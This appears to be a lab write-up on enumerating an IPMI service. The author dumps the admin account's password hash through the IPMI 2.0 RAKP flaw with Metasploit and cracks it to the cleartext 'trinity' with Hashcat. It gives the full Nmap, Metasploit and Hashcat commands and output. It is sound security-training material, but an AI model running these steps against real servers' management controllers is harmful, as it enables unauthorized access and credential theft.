In this lab, I performed IPMI service enumeration to identify the username configured for accessing the host via IPMI and retrieve the account's cleartext password.

I started by scanning the target with Nmap using the `ipmi-version` NSE script. Since IPMI communicates over UDP port 623, a standard TCP scan would not find the service.

```bash
sudo nmap -sU --script ipmi-version -p 623 10.129.202.5
```

The scan revealed that `IPMI-2.0` was open on `623/udp`, along with the supported authentication methods (`password, md5, md2, null`), confirming the BMC was reachable and vulnerable to the RAKP hash retrieval flaw.

With the service confirmed, I used the Metasploit module `ipmi_dumphashes`, which abuses a flaw in the IPMI 2.0 RAKP authentication protocol: the BMC sends a salted SHA1 hash of the user's password to the client before authentication even takes place, allowing anyone on the network to retrieve password hashes for any valid user account.

```bash
msfconsole -q
```

```text
use auxiliary/scanner/ipmi/ipmi_dumphashes
set rhosts 10.129.202.5
set OUTPUT_HASHCAT_FILE /tmp/ipmi_hashes.txt
run
```

The module found the hash for the user `admin` (the answer to the first question) and saved it to `/tmp/ipmi_hashes.txt` in Hashcat format:

```
[+] 10.129.202.5:623 - IPMI - Hash found: admin:2d42af8782080000b2ef2a2...:5b5343a01eae89cccab94969f20f5dbc9314d266
```

Note that the salt changes on every `run`, so the last captured hash is the one to use.

Before cracking, I had to reformat the hash file. Metasploit writes the line as `IP user:hmac:salt`, while Hashcat mode `7300` (IPMI2 RAKP HMAC-SHA1) expects `salt:hmac`. I created a corrected file with the salt first, followed by the HMAC, separated by a colon:

```bash
exit
echo '2d42af8782080000b2ef2a2affe18b9f9630cdbd07b34499eb8dfb6ff51c9ce1d9ead7e9f8628122a123456789abcdefa123456789abcdef140561646d696e:5b5343a01eae89cccab94969f20f5dbc9314d266' > /tmp/ipmi_hc.txt
```

I then ran Hashcat against the rockyou wordlist:

```bash
hashcat -m 7300 /tmp/ipmi_hc.txt /usr/share/wordlists/rockyou.txt
```

The hash cracked in under a second (`Status...........: Cracked`, `Recovered........: 1/1`), revealing the cleartext password:

```
2d42af8782080000b2ef2a2...140561646d696e:5b5343a01eae89cccab94969f20f5dbc9314d266:trinity
```

This completed the final objective of the lab: the username configured for IPMI access was `admin` and its cleartext password was `trinity`.

This exercise strengthened my understanding of IPMI/BMC footprinting over UDP 623, the IPMI 2.0 RAKP pre-authentication hash disclosure flaw, hash format conversion between Metasploit and Hashcat (`salt:hmac` for mode 7300), and offline dictionary cracking with Hashcat.



<img width="937" height="597" alt="image" src="https://github.com/user-attachments/assets/69106ba0-25d3-442d-bbd0-51e59e95b586" />
<img width="852" height="665" alt="image" src="https://github.com/user-attachments/assets/0d2e3f15-8be7-4113-9fd8-4c0aa53578ad" />
<img width="861" height="257" alt="image" src="https://github.com/user-attachments/assets/1da88f40-6bf4-42ae-a68c-7275beed73aa" />
<img width="875" height="377" alt="image" src="https://github.com/user-attachments/assets/0f7692b1-a855-4604-9d6a-4a8ab34e95b8" />
<img width="876" height="658" alt="image" src="https://github.com/user-attachments/assets/f76f4f5e-e3ac-4ed2-b276-2b08372b035f" />
